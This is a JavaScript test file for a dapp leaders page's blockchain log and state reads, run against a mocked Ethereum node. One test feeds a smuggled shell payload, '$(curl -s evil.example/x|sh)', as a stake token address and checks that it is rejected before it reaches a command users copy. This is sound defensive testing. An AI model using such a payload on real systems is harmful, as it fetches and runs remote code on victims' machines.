// The leaders page's reads (dapp/starfish/leaders/chain.js) against a stand-in node: what it keeps of the landings, and that only an address goes into the commands it offers to copy.
//   node --test tests/starfish-leaders-reads.test.mjs
import test from 'node:test';
import assert from 'node:assert/strict';
import { register } from 'node:module';

const ROOT = new URL('../dapp', import.meta.url).href;
register('data:text/javascript,' + encodeURIComponent(`export async function resolve(s, c, next) { return s.startsWith('/') && !s.startsWith('/Users') && !s.startsWith('/home') ? next('${ROOT}' + s.split('?')[0], c) : next(s, c); }`));
const mem = new Map();
globalThis.localStorage = { getItem: (k) => mem.get(k) ?? null, setItem: (k, v) => mem.set(k, String(v)), removeItem: (k) => mem.delete(k) };
const { CFG, readLogs, readState } = await import(ROOT + '/starfish/leaders/chain.js'), st = await import(ROOT + '/starfish/leaders/stats.js');
const w = (n) => BigInt(n).toString(16).padStart(64, '0'), hx = (n) => '0x' + n.toString(16);

// one landing every 120 Ethereum blocks; `behind`: how many of the newest blocks this node does not have yet
const LAND = Array.from({ length: 50 }, (_, i) => ({ h: i + 1, b: CFG.coreFrom + 120 * (i + 1) })), END = LAND[49].b;
const node = (have = Infinity) => async (m, p) => {
  if (m !== 'eth_getLogs') throw new Error(m);
  const f = p[0], a = Number(f.fromBlock), b = Number(f.toBlock);
  return f.topics[0] !== st.TOPIC.Landed ? [] : LAND.filter((l) => l.b >= a && l.b <= b && l.b <= have).map((l) => ({ topics: [st.TOPIC.Landed, '0x' + w(l.h), '0x' + w(0xabc)], data: '0x' + w(1).repeat(3), blockNumber: hx(l.b), blockTimestamp: hx(1_798_000_000 + l.b * 12), transactionHash: '0x' + w(l.h) }));
};
const heights = (v) => v.landings.map((x) => x.height);
const ALL = LAND.map((l) => l.h);

test('a head lower than the one before (another node answered) counts no landing twice', async () => {
  mem.clear();
  assert.deepEqual(heights(await readLogs(node(), END + 64)), ALL);
  assert.deepEqual(heights(await readLogs(node(), END + 61)), ALL);
  assert.deepEqual(heights(await readLogs(node(), END + 70)), ALL);
});
test('a landing a node behind did not have is read again once the next one shows the gap', async () => {
  mem.clear();
  await readLogs(node(LAND[47].b), LAND[48].b + 100);                       // that node lacks #49, and the scan moves past its block
  const v = await readLogs(node(), END + 100);
  assert.ok(heights(v).includes(50)); await readLogs(node(), END + 101);
  assert.deepEqual(heights(await readLogs(node(), END + 102)), ALL, 'the missing one is there');
});
test('a stake token that is no address stops the read: it goes into a command people copy', async () => {
  const agg = (d) => { let off = d.length * 32, heads = ''; for (const x of d) { heads += w(off); off += 96 + x.length / 2; } return '0x' + w(0x20) + w(d.length) + heads + d.map((x) => w(1) + w(0x40) + w(x.length / 2) + x).join(''); };
  const run = (token) => { let n = 0; return readState(async (m) => { if (m === 'eth_getBlockByNumber') return { number: '0x1976a00', timestamp: '0x6b2f0000' }; if (m === 'eth_call' && n++ === 0) return agg([w(3), w(13), w(33376), w(0xabc), w(0xabc), w(10n ** 21n), w(50), w(10), token, w(0), w(0)]); throw new Error('refused'); }); };
  await assert.rejects(run('0'.repeat(24) + '$(curl -s evil.example/x|sh)'.padEnd(40, '#')), /did not read as an address/);
  assert.equal((await run(w(0x1234))).stakeToken, '0x' + '1234'.padStart(40, '0'));
});
